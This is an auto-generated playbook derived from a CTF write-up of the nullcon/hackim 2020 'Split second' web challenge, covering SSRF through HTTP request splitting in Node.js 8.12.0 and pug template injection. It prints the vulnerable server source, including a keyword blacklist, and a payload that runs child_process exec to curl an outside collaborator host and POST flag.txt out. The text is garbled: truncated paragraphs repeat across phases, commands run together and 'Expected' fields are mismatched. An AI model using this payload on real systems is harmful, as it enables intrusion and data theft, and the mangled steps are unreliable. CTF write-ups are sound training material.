# Split second writeup nullcon/hackim ctf 2020

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BE12DD4B768C586A`
> Repository: Hope0351/CTF-collection
> Original path: 02-web/writeups/medium/split-second-writeup-nullcon-hackim-ctf-2020-96426070cb72.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/02-web/writeups/medium/split-second-writeup-nullcon-hackim-ctf-2020-96426070cb72.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Unknown
**Difficulty:** 

## Description

This is pretty simple. Just follow below step and you will be done: Create an AWS account launch an EC2 instance with default security groups. Amazon Machine Image (AMI) that i use was ubuntu. You can use any AMI as long as it is free and finally add a EBS root volume. A basic free tier ec2 config that i used* 3. If you are new to aws follow this simple tutorial ( there are a lot ) to launch your ec2 instance https://www.guru99.com/creating-amazon-ec2-instance.html 4. ssh to the ec2 instance using the key pair generated while creating the ec2 instance. Remember to set the permission of the ec2 keys to set to 400 i.e. read only by you 4. clone the repository for the web challenge ( https://github.com/nirajchoubey12/hackim2020-split-second.git ) into ec2 instance. You can also clone it from the nullcon 2020 github page ( if you think an unverified github repo can be malicious ). 5. Install

## Concept

Reproduce the documented solution for Split second writeup nullcon/hackim ctf 2020 and recover the flag.

## Objective

Reproduce the documented solution for Split second writeup nullcon/hackim ctf 2020 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/2 snippets parsed; none executed.

## Indicators

- Hosting the challenge on EC2
- Solving CTF challenge
- Solving CTF challenge (command 2)
- Solving CTF challenge (command 3)

## Tools

burpsuite, curl, python, file, git, docker

## Phases

### analysis: Hosting the challenge on EC2

This is pretty simple. Just follow below step and you will be done: Create an AWS account launch an EC2 instance with default security groups. Amazon Machine Image (AMI) that i use was ubuntu. You can use any AMI as long as it is free and finally add a EBS root volume. A basic free tier ec2 config that i used* 3. If you are new to aws follow this simple tutorial ( there are a lot ) to launch your ec2 instance https://www.guru99.com/creating-amazon-ec2-instance.html 4. ssh to the ec2 instance usi

```bash
sudo curl -L "https://github.com/docker/compose/releases/download/1.25.4/docker-compose-$(uname -s)-$(uname -m)" -o /usr/local/bin/docker-composesudo chmod +x /usr/local/bin/docker-compose
```

### analysis: Solving CTF challenge

This will involve few steps: Understanding the problem Creating the payload Getting the flag Understanding the problem Let’s start with the source code. Press ctrl+u to get the source page of the challenge web page. As we can see we have a hint in the form of a commented out code ( /source ). Going to the /source endpoint reveals what seems to be a source code of the internal files. Lets view this in source by pressing ctrl+u to get a better sense. Lets walk through the source code one by one Fi

```bash
//node 8.12.0
var express = require('express');
var app = express();
var fs = require('fs');
var path = require('path');
var http = require('http');
var pug = require('pug');

app.get('/', function(req, res) {
res.sendFile(path.join(__dirname + '/index.html'));
});

app.get('/source', function(req, res) {
res.sendFile(path.join(__dirname + '/source.html'));
});

app.get('/getMeme',function(req,res){
res.send('via GIPHY')

});

app.get('/flag', function(req, res) {
var ip = req.connection.remoteAddress;
console.log(ip);
if (ip.includes('127.0.0.1')) {
var authheader = req.headers['adminauth'];
var pug2 = decodeURI(req.headers['pug']);
var x=pug2.match(/[a-z]/g);
if(!x){
if (authheader === "secretpassword") {
var html = pug.render(pug2);
}
}
else{
res.send("No characters");
}
}
else{
res.send("You need to come from localhost");
}
});

app.get('/core', function(req, res) {
var q = req.query.q;
var resp = "";
if (q) {
var url = 'http://localhost:8081/getMeme?' + q
console.log(url)
var trigger = blacklist(url);
if (trigger === true) {
res.send("Errrrr, You have been Blocked");
} else {
try {
http.get(url, function(resp) {
resp.setEncoding('utf8');
resp.on('error', function(err) {
if (err.code === "ECONNRESET") {
console.log("Timeout occurs");
return;
}
});

resp.on('data', function(chunk) {
resps = chunk.toString();
res.send(resps);
}).on('error', (e) => {
res.send(e.message);});
});
} catch (error) {
console.log(error);
}
}
} else {
res.send("search param 'q' missing!");
}
})

function blacklist(url) {
var evilwords = ["global", "process","mainModule","require","root","child_process","exec","\"","'","!"];
var arrayLen = evilwords.length;
for (var i = 0; i < arrayLen; i++) {
const trigger = url.includes(evilwords[i]);
if (trigger === true) {
return true
}
}
}

var server = app.listen(8081, function() {
var host = server.address().address
var port = server.address().port
console.log("Example app listening at http://%s:%s", host, port)
})
```

**Expected:** reveals what seems to be a source code of the internal files.

**Fallback:** If above condition fails we get a response “you need to come from localhost” 4.

### analysis: Solving CTF challenge (command 2)

This will involve few steps: Understanding the problem Creating the payload Getting the flag Understanding the problem Let’s start with the source code. Press ctrl+u to get the source page of the challenge web page. As we can see we have a hint in the form of a commented out code ( /source ). Going to the /source endpoint reveals what seems to be a source code of the internal files. Lets view this in source by pressing ctrl+u to get a better sense. Lets walk through the source code one by one Fi

Documented artifact:
var ip = req.connection.remoteAddress;
if (ip.includes('127.0.0.1'))

**Expected:** reveals what seems to be a source code of the internal files.

**Fallback:** If above condition fails we get a response “you need to come from localhost” 4.

### analysis: Solving CTF challenge (command 3)

This will involve few steps: Understanding the problem Creating the payload Getting the flag Understanding the problem Let’s start with the source code. Press ctrl+u to get the source page of the challenge web page. As we can see we have a hint in the form of a commented out code ( /source ). Going to the /source endpoint reveals what seems to be a source code of the internal files. Lets view this in source by pressing ctrl+u to get a better sense. Lets walk through the source code one by one Fi

Documented artifact:
var authheader = req.headers['adminauth'];
var pug2 = decodeURI(req.headers['pug']);

**Expected:** reveals what seems to be a source code of the internal files.

**Fallback:** If above condition fails we get a response “you need to come from localhost” 4.

### analysis: Creating payload

Bypassing the localhost requirement Application is using Node.js 8.12.0 ( came to know via /source) which is vulnerable to http request splitting due to the way it handles the unicode. This article https://www.rfk.id.au/blog/entry/security-bugs-ssrf-via-request-splitting/ contain lot of details about it. I will tell you the crux of this issue. Node.js 8.12.0 encoding of unicode characters is flawed for few condition. For requests that do not include a body, Node.js defaults to using “latin1”, a

Documented artifact:
> Buffer.from('[http://{target_ip}:8081/core/?q=hshs\u{020D}\u{020A}'](http://{target_ip}:8081/core/?q=hshs%5Cu%7B020D%7D%5Cu%7B020A%7D%27), 'latin1').toString()
'[http://{target_ip}:8081/core/?q=hshs\r\n'](http://{target_ip}:8081/core/?q=hshs%5Cr%5Cn%27)
>

**Expected:** [http://{target_ip}:8081/core/?q=](http://{target_ip}:8081/core/?q=hshs)test HTTP/1.1 /r/n/r/nGET /flag HTTP/1.1/r/n
...
[http://{target_ip}:8081/core/?q=](http://{target_ip}:8081/core/?q=hshs)test%C8%A0HTTP%C8%AF1.1%C8%8D%C8%8A%C8%8D%C8%8AGET%C8%A0%C8%AFflag%C8%A0HTTP%C8%AF1.1%C8%8D%C8%8Aadminauth:secretpassword
...
-[]["constructor"]["constructor"]("console.log(this.process.mainModule.require('child_process').exec('curl burpcollab23232.burpcollaborator.net -X POST -d [@flag](http://twitter.com/flag).txt'))")()

### analysis: Creating payload (command 2)

Bypassing the localhost requirement Application is using Node.js 8.12.0 ( came to know via /source) which is vulnerable to http request splitting due to the way it handles the unicode. This article https://www.rfk.id.au/blog/entry/security-bugs-ssrf-via-request-splitting/ contain lot of details about it. I will tell you the crux of this issue. Node.js 8.12.0 encoding of unicode characters is flawed for few condition. For requests that do not include a body, Node.js defaults to using “latin1”, a

```text
from urllib.parse import quote, unquoteunicodechar = {
'/': quote('\u022f'.encode('utf-8')),
' ': quote('\u0220'.encode('utf-8')),
'\n': quote('\u020a'.encode('utf-8')),
'\r': quote('\u020d'.encode('utf-8'))
}print(unicodechar)//output: {'/': '%C8%AF', ' ': '%C8%A0', '\n': '%C8%8A', '\r': '%C8%8D'}
```

**Expected:** [http://{target_ip}:8081/core/?q=](http://{target_ip}:8081/core/?q=hshs)test HTTP/1.1 /r/n/r/nGET /flag HTTP/1.1/r/n
...
[http://{target_ip}:8081/core/?q=](http://{target_ip}:8081/core/?q=hshs)test%C8%A0HTTP%C8%AF1.1%C8%8D%C8%8A%C8%8D%C8%8AGET%C8%A0%C8%AFflag%C8%A0HTTP%C8%AF1.1%C8%8D%C8%8Aadminauth:secretpassword
...
-[]["constructor"]["constructor"]("console.log(this.process.mainModule.require('child_process').exec('curl burpcollab23232.burpcollaborator.net -X POST -d [@flag](http://twitter.com/flag).txt'))")()

### analysis: Creating payload (command 3)

Bypassing the localhost requirement Application is using Node.js 8.12.0 ( came to know via /source) which is vulnerable to http request splitting due to the way it handles the unicode. This article https://www.rfk.id.au/blog/entry/security-bugs-ssrf-via-request-splitting/ contain lot of details about it. I will tell you the crux of this issue. Node.js 8.12.0 encoding of unicode characters is flawed for few condition. For requests that do not include a body, Node.js defaults to using “latin1”, a

Documented artifact:
app.get('/flag', function(req, res) {
var ip = req.connection.remoteAddress;
console.log(ip);

**Expected:** [http://{target_ip}:8081/core/?q=](http://{target_ip}:8081/core/?q=hshs)test HTTP/1.1 /r/n/r/nGET /flag HTTP/1.1/r/n
...
[http://{target_ip}:8081/core/?q=](http://{target_ip}:8081/core/?q=hshs)test%C8%A0HTTP%C8%AF1.1%C8%8D%C8%8A%C8%8D%C8%8AGET%C8%A0%C8%AFflag%C8%A0HTTP%C8%AF1.1%C8%8D%C8%8Aadminauth:secretpassword
...
-[]["constructor"]["constructor"]("console.log(this.process.mainModule.require('child_process').exec('curl burpcollab23232.burpcollaborator.net -X POST -d [@flag](http://twitter.com/flag).txt'))")()

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `02-web/writeups/medium/split-second-writeup-nullcon-hackim-ctf-2020-96426070cb72.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/02-web/writeups/medium/split-second-writeup-nullcon-hackim-ctf-2020-96426070cb72.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
